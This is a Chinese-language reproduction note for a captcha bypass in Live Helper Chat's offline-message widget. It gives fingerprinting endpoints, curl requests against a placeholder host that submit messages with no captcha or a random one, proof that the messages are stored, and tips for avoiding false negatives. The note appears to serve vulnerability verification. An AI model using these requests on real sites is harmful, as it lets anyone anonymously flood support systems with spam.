# Live Helper Chat 访客离线留言 captcha 完全不校验 → 匿名批量写库

## 指纹
Live Helper Chat（PHP）前台 widget：
- `GET  /index.php/widgetrestapi/settings` → `{"vid":"<20hex>","hash":"<40hex>","hash_ts":...}`
- `POST /index.php/widgetrestapi/submitoffline`（JSON）→ `{"success":true,"hash":"<40hex>"}`
- 经典表单通道：`/index.php/chat/startchat/(offline)/true/(leaveamessage)/true/(department)/<id>`

## 前置
- 无需账号/Cookie。
- **必须用 Chrome UA**：部分实例按 UA 判定营业时间，非 Chrome 会返回「Mesai Saatleri Dışındayız」维护文案（最常见假阴性）。
- 先 GET settings 拿 vid 与 hash；department/theme 可从前端 react.app.js 或 settings 响应里取。

## 复现步骤
1) 取 vid/hash：
```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  'https://<HOST>/index.php/widgetrestapi/settings'
```

2) 完全不带 captcha 字段提交（widget v2 JSON）：
```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  -X POST 'https://<HOST>/index.php/widgetrestapi/submitoffline' \
  -H 'Content-Type: application/json' \
  -d '{"department":2,"theme":1,"mode":"embed","vid":"<vid>","fields":{"Username":"zz_test_1","Email":"zz_test_1@example.com","Question":"nocaptcha test"}}'
```

3) 再发一次带随机 40hex captcha 字段的同构请求 → 同样 `success:true` ⇒ 服务端不做真实校验。

4) 落库证明：用上一步返回的 hash 复提：
```json
{"hash":"<上一步 hash>","department":2,"theme":1,"mode":"embed","vid":"<vid>","fields":{"Question":"second message"}}
```
→ 回 `{"success":true,"hash":""}`，即服务端按 hash 命中已有离线 chat，未新建。

5) 经典表单通道同样不带 captcha：
`POST /index.php/chat/startchat/(offline)/true/(leaveamessage)/true/(department)/2`（multipart：Username/Email/Question）→ 200 + 正文「İsteğiniz gönderildi!」

## 判据
- 三种情况（不带 captcha / 随机 captcha / 匿名下发的真 hash）都返回 `success:true` 并生成新 hash = 校验缺失。
- 复提同一 hash 返回空 hash = 前次留言确实落库（服务端回查命中）。
- 仅「页面有 captcha 图片」不算漏洞，必须证明省略字段仍成功。

## 失败 / 常见误判
- 非 Chrome UA 被营业时间门挡住 → 返回维护文案，误判为不可用。
- department id 不存在 / fields 键名不符（Username/Email/Question）→ 返回校验错误。
- 目标版本确实强校验 captcha（如接了 Turnstile/recaptcha 且服务端 siteverify）→ 本方法失效，先看响应里是否出现 captcha 错误。
- 影响面：匿名批量写库、灌水骚扰客服、消耗工单资源；不直接导致数据外泄。